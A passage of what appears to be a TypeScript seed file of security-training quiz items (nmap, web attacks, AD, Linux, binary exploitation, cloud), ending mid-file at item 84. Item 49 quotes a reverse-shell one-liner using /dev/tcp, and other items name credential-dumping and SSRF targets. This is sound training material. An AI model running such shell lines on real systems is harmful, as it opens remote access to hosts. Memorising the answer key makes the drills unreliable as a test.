import type { GauntletItemSeed } from "./types";

/**
 * GAUNTLET — 100 rapid-fire items, 10 categories × 10.
 * Drill content for the timed Gauntlet mode. Answers are unambiguous and
 * factually correct; input answers are short (a number, flag, ID, or decoded
 * string). Points: easy 40–50, medium 55–65, hard 70–80.
 * Imported ONLY by prisma/seed.ts — never by app code.
 */
export const GAUNTLET: GauntletItemSeed[] = [
  // ---------------- Recon & Scanning (1–10) ----------------
  {
    id: 1,
    category: "Recon & Scanning",
    title: "Nmap Default Port Coverage",
    prompt:
      "Running a plain `nmap target.example` with no port arguments, how many TCP ports does the default scan probe (the nmap top-ports list)?",
    answer: { type: "input", accepted: ["1000"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 2,
    category: "Recon & Scanning",
    title: "Service Version Detection",
    prompt: "What does the nmap option `-sV` do?",
    answer: {
      type: "mcq",
      accepted: ["Probes open ports to identify the running service and its version"],
      options: [
        "Probes open ports to identify the running service and its version",
        "Scans all 65535 TCP ports by default",
        "Fingerprints the host operating system from TCP/IP stack behavior",
        "Runs a raw SYN half-open stealth scan",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 3,
    category: "Recon & Scanning",
    title: "OS Detection Flag",
    prompt: "Which single nmap option turns on host operating-system fingerprinting?",
    answer: {
      type: "mcq",
      accepted: ["-O"],
      options: ["-O", "-sV", "-sC", "-sT"],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 4,
    category: "Recon & Scanning",
    title: "Default Script Scan",
    prompt:
      "Which nmap option runs the default set of NSE scripts (equivalent to `--script=default`)?",
    answer: {
      type: "mcq",
      accepted: ["-sC"],
      options: ["-sC", "-sV", "-sS", "-sU"],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 5,
    category: "Recon & Scanning",
    title: "Certificate Transparency Lookup",
    prompt:
      "Subdomain enumeration often starts with certificate transparency data. Which free public search site — its domain is literally the tool's name — is the classic lookup for issued TLS certificates?",
    answer: { type: "input", accepted: ["crt.sh"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 6,
    category: "Recon & Scanning",
    title: "Hostname to IPv4 Record",
    prompt: "Which DNS record type maps a hostname directly to an IPv4 address?",
    answer: { type: "input", accepted: ["A"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 7,
    category: "Recon & Scanning",
    title: "Version-Leaking Header",
    prompt:
      "Which HTTP response header most commonly leaks the exact server software and version (e.g. `nginx/1.18.0`)?",
    answer: {
      type: "mcq",
      accepted: ["Server"],
      options: ["Server", "Referer", "Accept", "Origin"],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 8,
    category: "Recon & Scanning",
    title: "Banner Search Engine",
    prompt:
      "Which search engine indexes internet-exposed services by their banners — IP, port, product and version — rather than by web page content?",
    answer: { type: "input", accepted: ["Shodan"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 9,
    category: "Recon & Scanning",
    title: "Slowest Timing Template",
    prompt:
      "Nmap offers timing templates `-T0` through `-T5`. What characterizes `-T0`?",
    answer: {
      type: "mcq",
      accepted: [
        "The slowest, most evasive template — serial probes with long delays to avoid IDS rate alarms",
      ],
      options: [
        "The slowest, most evasive template — serial probes with long delays to avoid IDS rate alarms",
        "The fastest, most aggressive template — trades accuracy for raw speed",
        "A parallel scan hard-capped at 100 simultaneous hosts",
        "A UDP-only template that skips TCP entirely",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 10,
    category: "Recon & Scanning",
    title: "Full Connect Scan",
    prompt:
      "Which nmap scan type performs a complete TCP three-way handshake (connect scan) instead of a raw SYN scan — the default when raw sockets are unavailable?",
    answer: { type: "input", accepted: ["-sT"] },
    points: 60,
    difficulty: "medium",
  },

  // ---------------- Web Attacks (11–20) ----------------
  {
    id: 11,
    category: "Web Attacks",
    title: "SQL Line Comment",
    prompt:
      "In SQL injection payloads, which character sequence comments out the rest of the line in standard SQL syntax?",
    answer: {
      type: "mcq",
      accepted: ["--"],
      options: ["--", "//", "#!sh", "%%"],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 12,
    category: "Web Attacks",
    title: "Persistent XSS Class",
    prompt:
      "Which XSS class stores the payload in the application's database so other users are served it on later page views?",
    answer: {
      type: "mcq",
      accepted: ["Stored XSS"],
      options: ["Reflected XSS", "Stored XSS", "DOM-based XSS", "Self-XSS"],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 13,
    category: "Web Attacks",
    title: "OWASP Top 10 2021 #1",
    prompt: "Which category holds position A01 in the OWASP Top 10 (2021 edition)?",
    answer: {
      type: "mcq",
      accepted: ["Broken Access Control"],
      options: ["Injection", "Broken Access Control", "Security Misconfiguration", "Cryptographic Failures"],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 14,
    category: "Web Attacks",
    title: "IDOR Defined",
    prompt: "An Insecure Direct Object Reference (IDOR) vulnerability is best defined as:",
    answer: {
      type: "mcq",
      accepted: [
        "Accessing another user's object by changing an identifier because the app never verifies object-level authorization",
      ],
      options: [
        "Accessing another user's object by changing an identifier because the app never verifies object-level authorization",
        "Injecting SQL through an object's serialized field name",
        "Overwriting a DOM node's reference after page load",
        "Redirecting a request to an internal-only API object",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 15,
    category: "Web Attacks",
    title: "Template Injection Proof",
    prompt:
      "Which observation is the classic proof of server-side template injection (SSTI) in a Jinja2/Python template?",
    answer: {
      type: "mcq",
      accepted: ["{{7*7}} in user input renders as 49 in the response"],
      options: [
        "{{7*7}} in user input renders as 49 in the response",
        "alert(1) fires in the tester's own browser",
        "The response sets the HttpOnly cookie flag",
        "The payload ' OR 1=1-- returns all rows",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 16,
    category: "Web Attacks",
    title: "HttpOnly Attribute",
    prompt: "What does the HttpOnly cookie attribute accomplish?",
    answer: {
      type: "mcq",
      accepted: ["Blocks JavaScript from reading the cookie via document.cookie"],
      options: [
        "Encrypts the cookie value in transit",
        "Blocks JavaScript from reading the cookie via document.cookie",
        "Restricts the cookie to secure HTTPS connections",
        "Prevents the cookie being sent on cross-site requests",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 17,
    category: "Web Attacks",
    title: "MySQL Time-Based Blind",
    prompt:
      "In time-based blind SQL injection against MySQL, which built-in function stalls the query for N seconds to prove injection?",
    answer: {
      type: "mcq",
      accepted: ["SLEEP()"],
      options: ["WAITFOR DELAY", "pg_sleep()", "SLEEP()", "DBMS_LOCK.SLEEP"],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 18,
    category: "Web Attacks",
    title: "XXE Precondition",
    prompt: "An XML External Entity (XXE) injection fundamentally requires:",
    answer: {
      type: "mcq",
      accepted: ["An XML parser that resolves external entities while processing untrusted input"],
      options: [
        "An XML parser that resolves external entities while processing untrusted input",
        "A JSON endpoint that accepts nested arrays",
        "A browser with a legacy Java plugin enabled",
        "An unvalidated redirect in the sitemap controller",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 19,
    category: "Web Attacks",
    title: "Default Form Content-Type",
    prompt:
      "What is the default Content-Type an HTML form with only text fields submits via a plain POST?",
    answer: {
      type: "mcq",
      accepted: ["application/x-www-form-urlencoded"],
      options: [
        "application/json",
        "multipart/form-data",
        "application/x-www-form-urlencoded",
        "text/xml",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 20,
    category: "Web Attacks",
    title: "XSS Mitigation Header",
    prompt:
      "Which HTTP response header declares an allowlist of permitted script sources and is the primary header-based mitigation for XSS?",
    answer: { type: "input", accepted: ["Content-Security-Policy"] },
    points: 60,
    difficulty: "medium",
  },

  // ---------------- Networking & Protocols (21–30) ----------------
  {
    id: 21,
    category: "Networking & Protocols",
    title: "HTTPS Port",
    prompt: "What is the default TCP port for HTTPS?",
    answer: { type: "input", accepted: ["443"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 22,
    category: "Networking & Protocols",
    title: "SSH Port",
    prompt: "What is the default TCP port for SSH?",
    answer: { type: "input", accepted: ["22"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 23,
    category: "Networking & Protocols",
    title: "RDP Port",
    prompt: "What is the default TCP port for Microsoft Remote Desktop Protocol?",
    answer: { type: "input", accepted: ["3389"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 24,
    category: "Networking & Protocols",
    title: "TCP and UDP Layer",
    prompt: "TCP and UDP operate at which OSI layer?",
    answer: {
      type: "mcq",
      accepted: ["Transport layer (layer 4)"],
      options: [
        "Data link layer (layer 2)",
        "Network layer (layer 3)",
        "Transport layer (layer 4)",
        "Session layer (layer 5)",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 25,
    category: "Networking & Protocols",
    title: "IP Layer",
    prompt: "The Internet Protocol (IPv4) operates at which OSI layer?",
    answer: {
      type: "mcq",
      accepted: ["Network layer (layer 3)"],
      options: [
        "Physical layer (layer 1)",
        "Network layer (layer 3)",
        "Transport layer (layer 4)",
        "Application layer (layer 7)",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 26,
    category: "Networking & Protocols",
    title: "IPv4 to MAC Resolution",
    prompt:
      "On a local area network, which protocol resolves an IPv4 address to the matching MAC address?",
    answer: {
      type: "mcq",
      accepted: ["ARP"],
      options: ["DNS", "ARP", "DHCP", "ICMP"],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 27,
    category: "Networking & Protocols",
    title: "DNS Port",
    prompt: "What is the default port for DNS queries?",
    answer: { type: "input", accepted: ["53"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 28,
    category: "Networking & Protocols",
    title: "TLS Server Proof",
    prompt: "During a TLS handshake, what does the server present to prove its identity?",
    answer: {
      type: "mcq",
      accepted: ["A chain of X.509 certificates binding its identity to a public key"],
      options: [
        "A pre-shared symmetric key hash",
        "A chain of X.509 certificates binding its identity to a public key",
        "A Kerberos service ticket for the client",
        "An HMAC computed over the client's nonce only",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 29,
    category: "Networking & Protocols",
    title: "Kerberos Port",
    prompt: "What is the default TCP port for the Kerberos ticket exchange?",
    answer: { type: "input", accepted: ["88"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 30,
    category: "Networking & Protocols",
    title: "Modern SMB Port",
    prompt: "Modern SMB file sharing runs directly over which TCP port (no NetBIOS)?",
    answer: {
      type: "mcq",
      accepted: ["445"],
      options: ["137", "139", "445", "3389"],
    },
    points: 55,
    difficulty: "medium",
  },

  // ---------------- Windows & AD (31–40) ----------------
  {
    id: 31,
    category: "Windows & AD",
    title: "First Kerberos Ticket",
    prompt:
      "Which ticket does a Kerberos client obtain first from the KDC before requesting access to any service?",
    answer: { type: "input", accepted: ["TGT"] },
    points: 50,
    difficulty: "easy",
  },
  {
    id: 32,
    category: "Windows & AD",
    title: "Golden Ticket Secret",
    prompt:
      "A Kerberos golden ticket is forged by signing it with which secret material?",
    answer: {
      type: "mcq",
      accepted: ["The KRBTGT account's NTLM hash"],
      options: [
        "The domain administrator's password hash",
        "The KRBTGT account's NTLM hash",
        "The SQL service account's credentials",
        "A hardware security module's root key",
      ],
    },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 33,
    category: "Windows & AD",
    title: "Successful Logon Event",
    prompt: "Which Windows Security event ID records a successful logon?",
    answer: { type: "input", accepted: ["4624"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 34,
    category: "Windows & AD",
    title: "Failed Logon Event",
    prompt: "Which Windows Security event ID records a failed logon attempt?",
    answer: { type: "input", accepted: ["4625"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 35,
    category: "Windows & AD",
    title: "BloodHound's Job",
    prompt: "What does the BloodHound tool do for Active Directory analysis?",
    answer: {
      type: "mcq",
      accepted: [
        "Maps attack paths in Active Directory as a graph of users, groups, hosts and ACL relationships",
      ],
      options: [
        "Cracks NTLM hashes on GPU clusters",
        "Maps attack paths in Active Directory as a graph of users, groups, hosts and ACL relationships",
        "Synchronizes passwords between trusted domains",
        "Exports Kerberos tickets to a SIEM for scoring",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 36,
    category: "Windows & AD",
    title: "Mimikatz Logonpasswords",
    prompt:
      "What does mimikatz's `sekurlsa::logonpasswords` command extract?",
    answer: {
      type: "mcq",
      accepted: [
        "Credentials — hashes, tickets and plaintext where present — from LSASS process memory",
      ],
      options: [
        "Credentials — hashes, tickets and plaintext where present — from LSASS process memory",
        "Cached web credentials from the Edge browser profile",
        "BitLocker recovery keys from the TPM",
        "Only the local SAM database via the registry hive",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 37,
    category: "Windows & AD",
    title: "LAPS Function",
    prompt: "What does Microsoft LAPS (Local Administrator Password Solution) do?",
    answer: {
      type: "mcq",
      accepted: [
        "Stores a rotating, unique local administrator password for each machine as a computer attribute in AD",
      ],
      options: [
        "Encrypts the SYSVOL share with BitLocker",
        "Stores a rotating, unique local administrator password for each machine as a computer attribute in AD",
        "Disables the local administrator account on join",
        "Enforces SMB signing on domain controllers",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 38,
    category: "Windows & AD",
    title: "SYSVOL Contents",
    prompt: "What does the SYSVOL share replicate to every domain controller?",
    answer: {
      type: "mcq",
      accepted: ["Group Policy objects, templates and logon scripts"],
      options: [
        "NTDS.dit database partitions",
        "Group Policy objects, templates and logon scripts",
        "Kerberos ticket-granting caches",
        "DNS zone files exclusively",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 39,
    category: "Windows & AD",
    title: "Credential Dumping Technique",
    prompt:
      "What is the MITRE ATT&CK technique ID for OS Credential Dumping (LSASS memory, SAM, LSA secrets)?",
    answer: { type: "input", accepted: ["T1003"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 40,
    category: "Windows & AD",
    title: "NTLM Relay Mitigation",
    prompt: "Which mitigation most directly stops NTLM relay attacks against SMB?",
    answer: {
      type: "mcq",
      accepted: ["Enabling SMB signing on hosts"],
      options: [
        "Enabling SMB signing on hosts",
        "Renaming the local administrator account",
        "Enforcing a 20-character password policy",
        "Blocking ICMP at the perimeter firewall",
      ],
    },
    points: 60,
    difficulty: "medium",
  },

  // ---------------- Linux & Shells (41–50) ----------------
  {
    id: 41,
    category: "Linux & Shells",
    title: "Root UID",
    prompt: "What is the numeric user ID (UID) of the root account on Linux?",
    answer: { type: "input", accepted: ["0"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 42,
    category: "Linux & Shells",
    title: "Password Hash Storage",
    prompt: "On modern Linux, which file stores password hashes readable only by root?",
    answer: {
      type: "mcq",
      accepted: ["/etc/shadow"],
      options: ["/etc/passwd", "/etc/shadow", "/etc/group", "/etc/sudoers"],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 43,
    category: "Linux & Shells",
    title: "SUID Privilege Model",
    prompt: "A binary with the SUID bit set runs with which privileges?",
    answer: {
      type: "mcq",
      accepted: ["The file owner's privileges"],
      options: [
        "The invoking user's privileges",
        "The file owner's privileges",
        "Root privileges regardless of who owns the file",
        "The nobody account's privileges",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 44,
    category: "Linux & Shells",
    title: "sudo -l",
    prompt: "What does `sudo -l` report?",
    answer: {
      type: "mcq",
      accepted: ["The commands the current user is permitted to run via sudo"],
      options: [
        "The files the current user owns on the filesystem",
        "The commands the current user is permitted to run via sudo",
        "Every sudoers entry across the whole host",
        "A lock status of the user's account",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 45,
    category: "Linux & Shells",
    title: "Auth Log Location",
    prompt:
      "On Debian/Ubuntu, which log file records authentication events such as SSH logins and sudo use?",
    answer: {
      type: "mcq",
      accepted: ["/var/log/auth.log"],
      options: ["/var/log/auth.log", "/var/log/kern.log", "/var/log/dpkg.log", "/var/log/faillog only"],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 46,
    category: "Linux & Shells",
    title: "Shell History Forensics",
    prompt:
      "During a Linux intrusion review, which file commonly reconstructs the intruder's interactive shell commands?",
    answer: {
      type: "mcq",
      accepted: ["~/.bash_history"],
      options: ["~/.bash_history", "~/.profile", "/etc/motd", "~/.viminfo"],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 47,
    category: "Linux & Shells",
    title: "chmod 777",
    prompt: "What permission does `chmod 777 file` grant?",
    answer: {
      type: "mcq",
      accepted: ["Read, write and execute for user, group and everyone else"],
      options: [
        "Read and write for owner only, nothing for others",
        "Read, write and execute for user, group and everyone else",
        "Execute-only permission for all users",
        "Setuid plus read for the file owner",
      ],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 48,
    category: "Linux & Shells",
    title: "Enumerating SUID Binaries",
    prompt: "What does `find / -perm -4000 -type f 2>/dev/null` enumerate?",
    answer: {
      type: "mcq",
      accepted: ["Files with the SUID bit set"],
      options: [
        "World-writable files",
        "Files with the SUID bit set",
        "Files owned by the root user",
        "Files modified within the last 4000 minutes",
      ],
    },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 49,
    category: "Linux & Shells",
    title: "Bash TCP Pseudo-Device",
    prompt:
      "Which bash built-in pseudo-device file enables raw TCP connections in one-liners without netcat (e.g. `bash -i >& /dev/tcp/host/port`)?",
    answer: {
      type: "mcq",
      accepted: ["/dev/tcp"],
      options: ["/dev/tcp", "/proc/net", "/dev/net/tun", "/dev/loop0"],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 50,
    category: "Linux & Shells",
    title: "SSH Key Allowlist",
    prompt:
      "Which file in a user's ~/.ssh directory lists the public keys permitted to log in as that user over SSH?",
    answer: { type: "input", accepted: ["authorized_keys"] },
    points: 60,
    difficulty: "medium",
  },

  // ---------------- Crypto & Encoding (51–60) ----------------
  {
    id: 51,
    category: "Crypto & Encoding",
    title: "MD5 Hex Length",
    prompt: "An MD5 hash digest rendered in hexadecimal is how many characters long?",
    answer: { type: "input", accepted: ["32"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 52,
    category: "Crypto & Encoding",
    title: "SHA-1 Hex Length",
    prompt: "A SHA-1 digest rendered in hexadecimal is how many characters long?",
    answer: { type: "input", accepted: ["40"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 53,
    category: "Crypto & Encoding",
    title: "SHA-256 Hex Length",
    prompt: "A SHA-256 digest rendered in hexadecimal is how many characters long?",
    answer: { type: "input", accepted: ["64"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 54,
    category: "Crypto & Encoding",
    title: "Base64 Decode",
    prompt: "Decode the Base64 string `aGFja2Vy` — what is the plaintext?",
    answer: { type: "input", accepted: ["hacker"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 55,
    category: "Crypto & Encoding",
    title: "Base64 Alphabet Symbols",
    prompt:
      "Beyond A–Z, a–z and 0–9, which two characters complete the standard (RFC 4648) Base64 alphabet?",
    answer: {
      type: "mcq",
      accepted: ["+ and /"],
      options: ["+ and /", "- and _", "* and ^", "& and %"],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 56,
    category: "Crypto & Encoding",
    title: "Encoding vs Encryption",
    prompt: "What is the key difference between encoding and encryption?",
    answer: {
      type: "mcq",
      accepted: [
        "Encoding is reversible by anyone who knows the scheme — no secret key is involved",
      ],
      options: [
        "Encoding is reversible by anyone who knows the scheme — no secret key is involved",
        "Encoding requires a 256-bit key to reverse",
        "Encoding output is always safe to store in a database",
        "Encryption is only reversible with a symmetric keypair",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 57,
    category: "Crypto & Encoding",
    title: "ROT13",
    prompt: "Apply ROT13 to the string `uryyb` — what plaintext results?",
    answer: { type: "input", accepted: ["hello"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 58,
    category: "Crypto & Encoding",
    title: "JWT Algorithm Claim",
    prompt: "In a JSON Web Token, which segment declares the signing algorithm (e.g. HS256, none)?",
    answer: {
      type: "mcq",
      accepted: ["The first segment — the base64url-encoded header"],
      options: [
        "The first segment — the base64url-encoded header",
        "The second segment — the payload",
        "The third segment — the signature",
        "A separate X-JWT-Alg HTTP header",
      ],
    },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 59,
    category: "Crypto & Encoding",
    title: "bcrypt Cost Factor",
    prompt:
      "Raising a bcrypt hash's cost parameter from 10 to 11 has what effect on the hashing workload?",
    answer: {
      type: "mcq",
      accepted: ["It doubles the work — bcrypt runs 2^cost key-setup iterations"],
      options: [
        "It doubles the work — bcrypt runs 2^cost key-setup iterations",
        "It adds a fixed 11-millisecond delay",
        "It squares the salt length",
        "It switches the internal digest to SHA-512",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 60,
    category: "Crypto & Encoding",
    title: "AES Block Size",
    prompt: "AES encrypts data in fixed blocks of how many bits, regardless of key length?",
    answer: {
      type: "mcq",
      accepted: ["128 bits"],
      options: ["64 bits", "128 bits", "256 bits", "512 bits"],
    },
    points: 60,
    difficulty: "medium",
  },

  // ---------------- Binary & Pwn (61–70) ----------------
  {
    id: 61,
    category: "Binary & Pwn",
    title: "Control-Flow Register",
    prompt:
      "In a classic 32-bit x86 stack-smashing overflow, control is hijacked by overwriting the saved value of which register?",
    answer: { type: "input", accepted: ["EIP"] },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 62,
    category: "Binary & Pwn",
    title: "Canary Abort Handler",
    prompt:
      "When a stack canary value is corrupted on function return, which runtime function aborts the program?",
    answer: {
      type: "mcq",
      accepted: ["__stack_chk_fail"],
      options: ["__stack_chk_fail", "abort_on_overflow", "__guard_check", "segfault_handler"],
    },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 63,
    category: "Binary & Pwn",
    title: "NX Bit Effect",
    prompt: "What does the NX (No-eXecute) bit do?",
    answer: {
      type: "mcq",
      accepted: [
        "Marks memory pages such as the stack non-executable, so injected shellcode cannot run",
      ],
      options: [
        "Marks memory pages such as the stack non-executable, so injected shellcode cannot run",
        "Randomizes the stack address between executions",
        "Encrypts return addresses on the stack",
        "Requires payloads to be digitally signed",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 64,
    category: "Binary & Pwn",
    title: "ASLR Effect",
    prompt: "What does Address Space Layout Randomization (ASLR) change?",
    answer: {
      type: "mcq",
      accepted: [
        "Randomizes the placement of stack, heap and libraries at each execution",
      ],
      options: [
        "Encrypts memory pages with a per-boot key",
        "Randomizes the placement of stack, heap and libraries at each execution",
        "Prevents allocation of new buffers at runtime",
        "Disables core dumps and ptrace",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 65,
    category: "Binary & Pwn",
    title: "ROP vs NX",
    prompt: "How does return-oriented programming (ROP) defeat the NX mitigation?",
    answer: {
      type: "mcq",
      accepted: [
        "It chains existing instruction sequences (gadgets) ending in ret, reusing code already marked executable",
      ],
      options: [
        "It chains existing instruction sequences (gadgets) ending in ret, reusing code already marked executable",
        "It flips the NX bit off at runtime via a syscall gadget",
        "It compresses shellcode below the canary size limit",
        "It injects a new executable segment into the ELF header",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 66,
    category: "Binary & Pwn",
    title: "x86 Byte Order",
    prompt: "The x86 and x86-64 architectures use which byte order?",
    answer: {
      type: "mcq",
      accepted: ["Little-endian"],
      options: ["Big-endian", "Little-endian", "Bi-endian, defaulting to big", "PDP-11 middle-endian"],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 67,
    category: "Binary & Pwn",
    title: "Format String Origin",
    prompt: "A format string vulnerability arises when:",
    answer: {
      type: "mcq",
      accepted: [
        "User-controlled input becomes the format argument of a printf-family call, enabling %x/%n reads and writes",
      ],
      options: [
        "User-controlled input becomes the format argument of a printf-family call, enabling %x/%n reads and writes",
        "A string is output to HTML without entity encoding",
        "The compiler pads buffers with whitespace format characters",
        "A file path contains URL-encoded %20 sequences",
      ],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 68,
    category: "Binary & Pwn",
    title: "GOT Overwrite Impact",
    prompt: "Overwriting an entry in the Global Offset Table (GOT) lets an attacker:",
    answer: {
      type: "mcq",
      accepted: [
        "Redirect calls to a library function to attacker-chosen code",
      ],
      options: [
        "Redirect calls to a library function to attacker-chosen code",
        "Change the ELF entry point recorded in the header",
        "Bypass the PLT's built-in checksum verification",
        "Unmap the stack from the process image",
      ],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 69,
    category: "Binary & Pwn",
    title: "First Argument Register",
    prompt:
      "In the x86-64 System V calling convention, which register carries the first argument to a function — the register a ROP chain sets before calling system() or write()?",
    answer: { type: "input", accepted: ["RDI"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 70,
    category: "Binary & Pwn",
    title: "Mitigation Summary Tool",
    prompt:
      "Which tool prints a binary's exploit mitigations at a glance (NX, stack canary, PIE, RELRO)?",
    answer: {
      type: "mcq",
      accepted: ["checksec"],
      options: ["checksec", "objdump -h", "readelf -d", "strings"],
    },
    points: 55,
    difficulty: "medium",
  },

  // ---------------- Cloud & Containers (71–80) ----------------
  {
    id: 71,
    category: "Cloud & Containers",
    title: "Listing Pods",
    prompt: "Which kubectl command lists the pods in the current namespace?",
    answer: {
      type: "mcq",
      accepted: ["kubectl get pods"],
      options: [
        "kubectl get pods",
        "kubectl list pods --namespace",
        "kubectl show pods",
        "kubectl describe all -pods",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 72,
    category: "Cloud & Containers",
    title: "Kubernetes Secret Encoding",
    prompt:
      "Kubernetes stores Secret object values in which reversible format (it is encoding, not encryption)?",
    answer: { type: "input", accepted: ["base64"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 73,
    category: "Cloud & Containers",
    title: "EC2 Metadata Address",
    prompt:
      "What is the link-local IPv4 address of the EC2 instance metadata service that SSRF attackers target?",
    answer: { type: "input", accepted: ["169.254.169.254"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 74,
    category: "Cloud & Containers",
    title: "Docker Socket Path",
    prompt: "The Docker daemon's UNIX socket is found at which well-known path?",
    answer: { type: "input", accepted: ["/var/run/docker.sock"] },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 75,
    category: "Cloud & Containers",
    title: "Mounting docker.sock",
    prompt:
      "Why is mounting /var/run/docker.sock into a container considered a host compromise?",
    answer: {
      type: "mcq",
      accepted: [
        "It effectively gives the container root control of the Docker daemon — a full container escape",
      ],
      options: [
        "It grants the container read-only access to host images",
        "It effectively gives the container root control of the Docker daemon — a full container escape",
        "It only enables log streaming between container and host",
        "It disables seccomp filtering for that container alone",
      ],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 76,
    category: "Cloud & Containers",
    title: "Anonymous ListBucket",
    prompt: "Anonymous ListBucket permission on an S3-style bucket allows an attacker to:",
    answer: {
      type: "mcq",
      accepted: ["Enumerate every object key stored in the bucket"],
      options: [
        "Upload arbitrary objects into the bucket",
        "Enumerate every object key stored in the bucket",
        "Replace the bucket's access policy",
        "Read only objects whose exact keys were already known",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 77,
    category: "Cloud & Containers",
    title: "IMDSv2 Defense",
    prompt: "How does IMDSv2 harden the EC2 metadata service against SSRF-based credential theft?",
    answer: {
      type: "mcq",
      accepted: [
        "It requires a session token obtained via a PUT request with a hop limit, defeating simple GET-based SSRF",
      ],
      options: [
        "It binds the service to IPv6 only",
        "It requires a session token obtained via a PUT request with a hop limit, defeating simple GET-based SSRF",
        "It signs every metadata response with KMS",
        "It removes the identity credentials endpoint entirely",
      ],
    },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 78,
    category: "Cloud & Containers",
    title: "Kubelet Port",
    prompt: "On which TCP port does the kubelet API listen by default?",
    answer: { type: "input", accepted: ["10250"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 79,
    category: "Cloud & Containers",
    title: "Terraform State Risk",
    prompt: "Why is a leaked Terraform state file a security incident?",
    answer: {
      type: "mcq",
      accepted: [
        "It can contain secrets — database passwords, cloud keys — stored in plaintext next to resource definitions",
      ],
      options: [
        "It can contain secrets — database passwords, cloud keys — stored in plaintext next to resource definitions",
        "It contains only resource IDs and region names",
        "It is signed by a hardware security module",
        "It auto-expires 24 hours after apply",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 80,
    category: "Cloud & Containers",
    title: "Replica Workload Object",
    prompt:
      "In Kubernetes, which workload object declaratively keeps N identical pod replicas running and self-heals failed pods?",
    answer: {
      type: "mcq",
      accepted: ["A Deployment"],
      options: ["A Dockerfile", "A Deployment", "A kubelet", "A Helm repository"],
    },
    points: 45,
    difficulty: "easy",
  },

  // ---------------- Detection & Purple (81–90) ----------------
  {
    id: 81,
    category: "Detection & Purple",
    title: "Sysmon Telemetry",
    prompt:
      "Which Microsoft service driver (configured via XML) gives Windows hosts SIEM-grade process, network-connection and file telemetry beyond default auditing?",
    answer: { type: "input", accepted: ["Sysmon"] },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 82,
    category: "Detection & Purple",
    title: "Credential Access Tactic",
    prompt: "What is the MITRE ATT&CK tactic ID for Credential Access?",
    answer: { type: "input", accepted: ["TA0006"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 83,
    category: "Detection & Purple",
    title: "PowerShell Sub-Technique",
    prompt:
      "What is the MITRE ATT&CK sub-technique ID for the Windows Command and Scripting Interpreter: PowerShell?",
    answer: { type: "input", accepted: ["T1059.001"] },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 84,
    category: "Detection & Purple",
    title: "Sigma Rule Format",
